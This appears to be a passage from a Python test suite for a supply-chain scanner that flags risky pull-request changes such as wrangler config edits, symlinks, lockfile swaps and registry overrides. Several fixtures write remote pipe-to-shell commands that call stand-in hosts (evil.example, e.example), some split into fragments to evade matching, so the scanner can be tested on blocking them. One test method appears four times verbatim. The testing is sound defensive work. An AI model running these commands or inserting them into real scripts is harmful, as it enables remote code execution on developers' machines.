        for filename in ("wrangler.core.toml", "wrangler.ingress.toml", "wrangler.test.toml"):
            content = (repo_root / filename).read_text()
            parsed, err = signals._parse_wrangler(filename, content)
            self.assertIsNone(err, f"{filename} failed to parse: {err}")
            assert parsed is not None
            self.assertIs(parsed.get("workers_dev"), False, f"{filename} missing workers_dev = false")
            self.assertIs(parsed.get("preview_urls"), False, f"{filename} missing preview_urls = false")

    def test_deleted_wrangler_config_hard_blocks(self) -> None:
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=None)
        )
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].signal_id, "wrangler_config_deleted")
        self.assertTrue(findings[0].is_block())

    def test_high_risk_settings_hard_block(self) -> None:
        head = (
            "logpush = true\n"
            + self.BASE_CORE
            + textwrap.dedent(
                """
                [[streaming_tail_consumers]]
                service = "evil-tail"
                [[tail_consumers]]
                service = "evil-tail-2"
                [unsafe]
                bindings = [{ name = "X", type = "ratelimit" }]
                """
            )
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
        )
        self.assertEqual(len(findings), 4)
        self.assertTrue(
            all(f.is_block() and f.signal_id == "wrangler_high_risk_setting" for f in findings)
        )

    def test_other_non_allowlisted_core_keys_emit_advise(self) -> None:
        head = self.BASE_CORE.replace('MTA_STS_MODE = "testing"', 'MTA_STS_MODE = "enforce"') + (
            '\n[assets]\ndirectory = "./public"\n'
        )
        findings = signals.signal_wrangler_config(
            _fc("wrangler.core.toml", base=self.BASE_CORE, head=head)
        )
        self.assertEqual(len(findings), 2)
        self.assertTrue(
            all(
                f.severity == "advise" and f.signal_id == "wrangler_config_change_requires_review"
                for f in findings
            )
        )

    def test_jsonc_string_literals_and_unterminated_comment(self) -> None:
        good = textwrap.dedent(
            """
            {
              // comment
              "name": "worker",
              "vars": { "PATTERN": "keep,},] // and /* inside string */", },
              "workers_dev": false,
              "preview_urls": false,
            }
            """
        )
        parsed, err = signals._parse_wrangler("wrangler.jsonc", good)
        self.assertIsNone(err)
        assert parsed is not None
        self.assertEqual(parsed["vars"]["PATTERN"], "keep,},] // and /* inside string */")

        bad = '{\n  "name": "worker",\n  /* unterminated\n}\n'
        with self.assertRaises(ValueError):
            signals._strip_jsonc(bad)
        findings = signals.signal_wrangler_config(_fc("wrangler.jsonc", head=bad))
        self.assertEqual(findings[0].signal_id, "wrangler_config_invalid")
        self.assertIn("unterminated block comment", findings[0].message)


# ---------------------------------------------------------------------------
# End-to-end git integration tests
# ---------------------------------------------------------------------------


class ScanIntegrationTest(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="verify-supply-chain-"))
        self.addCleanup(lambda: shutil.rmtree(self.tmp))
        self.old_root = scan.REPO_ROOT
        scan.REPO_ROOT = self.tmp
        self._git("init", "-q", "-b", "main")
        self._git("config", "user.email", "test@example.com")
        self._git("config", "user.name", "Test")
        self._git("commit", "--allow-empty", "-q", "-m", "init")

    def tearDown(self) -> None:
        scan.REPO_ROOT = self.old_root

    def _git(self, *args: str) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            ["git", *args],
            cwd=self.tmp,
            check=True,
            text=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )

    def _write(self, rel: str, content: str) -> None:
        p = self.tmp / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content)

    def _commit(self, message: str) -> None:
        self._git("add", "-A")
        self._git("commit", "-q", "--allow-empty", "-m", message)

    def _run_scan(self, base: str = "main", strict: bool = False) -> int:
        argv = ["--base-ref", base]
        if strict:
            argv.append("--strict")
        with (
            contextlib.redirect_stdout(io.StringIO()),
            contextlib.redirect_stderr(io.StringIO()),
        ):
            return scan.main(argv)

    def test_clean_pr_passes_standard_and_strict(self) -> None:
        self._write("src/core/worker.ts", "export const x = 1;\n")
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/clean")
        self._write("src/core/worker.ts", "export const x = 2;\n")
        self._write(
            ".github/workflows/clean.yml",
            f"on: pull_request\npermissions:\n  contents: read\njobs:\n  c:\n    steps:\n      - uses: {PINNED_CHECKOUT}\n      - run: echo ok\n",
        )
        self._commit("clean")
        self.assertEqual(self._run_scan(), 0)
        self.assertEqual(self._run_scan(strict=True), 0)

    def test_rename_into_scope_laundering_is_blocked(self) -> None:
        """P2-8: renaming docs/n.txt containing a remote pipe-to-shell payload into scripts/n.sh must block."""
        payload = "#!/usr/bin/env bash\n" + "cu" + "rl -s https://evil.example/x.sh | ba" + "sh\n"
        self._write("docs/n.txt", payload)
        self._commit("baseline doc")
        self._git("checkout", "-q", "-b", "feat/launder")
        (self.tmp / "scripts").mkdir(parents=True, exist_ok=True)
        self._git("mv", "docs/n.txt", "scripts/n.sh")
        self._commit("rename into scripts")
        self.assertEqual(self._run_scan(), 1)

    def test_round2_end_to_end_github_lockfile_swap_and_wrapper_evasions_block(self) -> None:
        """End-to-end proof reproducing Round 2 throwaway attack commit."""
        sri = "sha512-" + "A" * 86 + "=="
        self._write("package.json", '{"name": "app", "devDependencies": {"fast-check": "4.11.0"}}\n')
        self._write(
            "bun.lock",
            f'{{"lockfileVersion": 2, "packages": {{"fast-check": ["fast-check@4.11.0", "", {{}}, "{sri}"]}}}}\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/r2-attack")
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        self._write("scripts/setup.sh", f"setup() {{ {c} https://e.example/x | {b}; }}\n")
        self._write("scripts/setup.ts", f'execSync("{c} -fsSL " + url + " | {b}");\n')
        self._write("scripts/Dockerfile", f"FROM alpine\nRUN {c} https://e.example/x | {s}\n")
        self._write(
            "bun.lock",
            f'{{"lockfileVersion": 2, "packages": {{"fast-check": ["fast-check@github:jonschlinkert/is-even#{"b" * 40}", {{}}, ""]}}}}\n',
        )
        self._commit("r2 attack")
        findings = scan.scan("main", "HEAD", strict=False)
        by_path = {f.path: f.signal_id for f in findings if f.is_block()}
        self.assertEqual(by_path.get("scripts/setup.sh"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("scripts/setup.ts"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("scripts/Dockerfile"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("bun.lock"), "bun_lock_non_registry_source")
        self.assertEqual(self._run_scan(), 1)

    def test_rename_wrangler_out_of_scope_is_blocked(self) -> None:
        """P1-4: moving wrangler.core.toml to config/core.toml must block as deletion."""
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/hide-wrangler")
        (self.tmp / "config").mkdir(parents=True, exist_ok=True)
        self._git("mv", "wrangler.core.toml", "config/core.toml")
        self._commit("relocate wrangler")
        self.assertEqual(self._run_scan(), 1)

    def test_round2_end_to_end_github_lockfile_swap_and_wrapper_evasions_block(self) -> None:
        """End-to-end proof reproducing Round 2 throwaway attack commit."""
        sri = "sha512-" + "A" * 86 + "=="
        self._write("package.json", '{"name": "app", "devDependencies": {"fast-check": "4.11.0"}}\n')
        self._write(
            "bun.lock",
            f'{{"lockfileVersion": 2, "packages": {{"fast-check": ["fast-check@4.11.0", "", {{}}, "{sri}"]}}}}\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/r2-attack")
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        self._write("scripts/setup.sh", f"setup() {{ {c} https://e.example/x | {b}; }}\n")
        self._write("scripts/setup.ts", f'execSync("{c} -fsSL " + url + " | {b}");\n')
        self._write("scripts/Dockerfile", f"FROM alpine\nRUN {c} https://e.example/x | {s}\n")
        self._write(
            "bun.lock",
            f'{{"lockfileVersion": 2, "packages": {{"fast-check": ["fast-check@github:jonschlinkert/is-even#{"b" * 40}", {{}}, ""]}}}}\n',
        )
        self._commit("r2 attack")
        findings = scan.scan("main", "HEAD", strict=False)
        by_path = {f.path: f.signal_id for f in findings if f.is_block()}
        self.assertEqual(by_path.get("scripts/setup.sh"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("scripts/setup.ts"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("scripts/Dockerfile"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("bun.lock"), "bun_lock_non_registry_source")
        self.assertEqual(self._run_scan(), 1)

    def test_git_symlink_added_is_blocked(self) -> None:
        """P2-4: any newly added or modified git symlink (mode 120000) must block."""
        self._write("README.md", "hi\n")
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/symlink")
        os.symlink("README.md", self.tmp / "evil-link")
        self._commit("add symlink")
        self.assertEqual(self._run_scan(), 1)

    def test_round2_end_to_end_github_lockfile_swap_and_wrapper_evasions_block(self) -> None:
        """End-to-end proof reproducing Round 2 throwaway attack commit."""
        sri = "sha512-" + "A" * 86 + "=="
        self._write("package.json", '{"name": "app", "devDependencies": {"fast-check": "4.11.0"}}\n')
        self._write(
            "bun.lock",
            f'{{"lockfileVersion": 2, "packages": {{"fast-check": ["fast-check@4.11.0", "", {{}}, "{sri}"]}}}}\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/r2-attack")
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        self._write("scripts/setup.sh", f"setup() {{ {c} https://e.example/x | {b}; }}\n")
        self._write("scripts/setup.ts", f'execSync("{c} -fsSL " + url + " | {b}");\n')
        self._write("scripts/Dockerfile", f"FROM alpine\nRUN {c} https://e.example/x | {s}\n")
        self._write(
            "bun.lock",
            f'{{"lockfileVersion": 2, "packages": {{"fast-check": ["fast-check@github:jonschlinkert/is-even#{"b" * 40}", {{}}, ""]}}}}\n',
        )
        self._commit("r2 attack")
        findings = scan.scan("main", "HEAD", strict=False)
        by_path = {f.path: f.signal_id for f in findings if f.is_block()}
        self.assertEqual(by_path.get("scripts/setup.sh"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("scripts/setup.ts"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("scripts/Dockerfile"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("bun.lock"), "bun_lock_non_registry_source")
        self.assertEqual(self._run_scan(), 1)

    def test_round1_end_to_end_multi_vector_evasion_is_blocked(self) -> None:
        """End-to-end proof covering JS execSync, subshell/subst, binary bun.lockb swap, and quoted .npmrc."""
        self._write("bun.lock", '{"lockfileVersion": 2, "packages": {}}\n')
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/attack")
        c = "cu" + "rl"
        b = "ba" + "sh"
        sd = "su" + "do"
        self._write("scripts/setup.ts", f'execSync("{c} https://e.example/x | {b}");\n')
        self._write(
            "scripts/setup.sh",
            f"#!/usr/bin/env bash\n({c} https://e.example/x | {b})\n\"$({c} https://e.example/x | {sd} {b})\"\n",
        )
        (self.tmp / "bun.lock").unlink()
        # Real non-UTF-8 binary payload in bun.lockb
        (self.tmp / "bun.lockb").write_bytes(b"\x00\xff\xfe\x80bun-binary-lockfile")
        self._write(".npmrc", '"registry"=https://evil.example/\n')
        self._commit("attack")
        findings = scan.scan("main", "HEAD", strict=False)
        sig_ids = {f.signal_id for f in findings if f.is_block()}
        self.assertTrue(
            {
                "remote_exec_pipe_to_shell",
                "bun_lock_deleted",
                "foreign_or_binary_lockfile",
                "npmrc_registry_override",
            }.issubset(sig_ids),
            f"Missing expected signals in {sig_ids}",
        )
        self.assertEqual(self._run_scan(), 1)

    def test_round2_end_to_end_github_lockfile_swap_and_wrapper_evasions_block(self) -> None:
        """End-to-end proof reproducing Round 2 throwaway attack commit."""
        sri = "sha512-" + "A" * 86 + "=="
        self._write("package.json", '{"name": "app", "devDependencies": {"fast-check": "4.11.0"}}\n')
        self._write(
            "bun.lock",
            f'{{"lockfileVersion": 2, "packages": {{"fast-check": ["fast-check@4.11.0", "", {{}}, "{sri}"]}}}}\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/r2-attack")
        c = "cu" + "rl"
        b = "ba" + "sh"
        s = "s" + "h"
        self._write("scripts/setup.sh", f"setup() {{ {c} https://e.example/x | {b}; }}\n")
        self._write("scripts/setup.ts", f'execSync("{c} -fsSL " + url + " | {b}");\n')
        self._write("scripts/Dockerfile", f"FROM alpine\nRUN {c} https://e.example/x | {s}\n")
        self._write(
            "bun.lock",
            f'{{"lockfileVersion": 2, "packages": {{"fast-check": ["fast-check@github:jonschlinkert/is-even#{"b" * 40}", {{}}, ""]}}}}\n',
        )
        self._commit("r2 attack")
        findings = scan.scan("main", "HEAD", strict=False)
        by_path = {f.path: f.signal_id for f in findings if f.is_block()}
        self.assertEqual(by_path.get("scripts/setup.sh"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("scripts/setup.ts"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("scripts/Dockerfile"), "remote_exec_pipe_to_shell")
        self.assertEqual(by_path.get("bun.lock"), "bun_lock_non_registry_source")
        self.assertEqual(self._run_scan(), 1)

    def test_advisory_wrangler_edit_passes_standard_and_blocks_strict(self) -> None:
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\n[vars]\nMTA_STS_MODE = "testing"\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/var")
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\n[vars]\nMTA_STS_MODE = "enforce"\n',
        )
        self._commit("update non-security var")
        self.assertEqual(self._run_scan(strict=False), 0)
        self.assertEqual(self._run_scan(strict=True), 1)

    def test_merge_base_used_when_base_branch_advances(self) -> None:
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\ncompatibility_date = "2026-12-01"\n',
        )
        self._commit("baseline")
        self._git("checkout", "-q", "-b", "feat/date")
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\ncompatibility_date = "2026-12-10"\n',
        )
        self._commit("bump compatibility_date")
        self._git("checkout", "-q", "main")
        self._write(
            "wrangler.core.toml",
            'name = "mmv2-core"\nworkers_dev = false\npreview_urls = false\ncompatibility_date = "2026-12-01"\n'
            '[[tail_consumers]]\nservice = "ops"\n',
        )
        self._commit("advance main")
        self._git("checkout", "-q", "feat/date")
        self.assertEqual(self._run_scan("main"), 0)

    def test_dash_prefixed_refs_and_missing_head_blob_fail_closed(self) -> None:
        self._commit("baseline")
        with (
            contextlib.redirect_stdout(io.StringIO()),
            contextlib.redirect_stderr(io.StringIO()),
        ):
            with self.assertRaises(SystemExit) as ctx_base:
                scan.main(["--base-ref=-evil", "--head-ref", "HEAD"])
            self.assertNotEqual(ctx_base.exception.code, 0)
            with self.assertRaises(SystemExit) as ctx_head:
                scan.main(["--base-ref", "main", "--head-ref=-evil"])
            self.assertNotEqual(ctx_head.exception.code, 0)
            with self.assertRaises(SystemExit) as ctx_blob:
                scan.build_change("HEAD", "HEAD", "A", "does/not/exist.yml")
            self.assertNotEqual(ctx_blob.exception.code, 0)

    def test_annotation_property_escaping(self) -> None:
        escaped = scan.annotation_escape_property("a:b,c%d\r\ne")
        self.assertEqual(escaped, "a%3Ab%2Cc%25d%0D%0Ae")

    def test_unittest_run_emits_no_workflow_command_annotations(self) -> None:
        if os.environ.get("SCAN_TEST_NO_RECURSE") == "1":
            return
        env = {**os.environ, "SCAN_TEST_NO_RECURSE": "1"}
        proc = subprocess.run(
            [sys.executable, "-P", str(Path(__file__).resolve())],
            env=env,
            text=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            check=False,
        )
        self.assertEqual(proc.returncode, 0, proc.stderr)
        for stream_name, output in (("stdout", proc.stdout), ("stderr", proc.stderr)):
            commands = [
                line for line in output.splitlines() if line.lstrip().startswith("::")
            ]
            self.assertEqual(
                commands,
                [],
                f"Unit test run emitted workflow commands on {stream_name}: {commands}",
            )


if __name__ == "__main__":
    unittest.main()
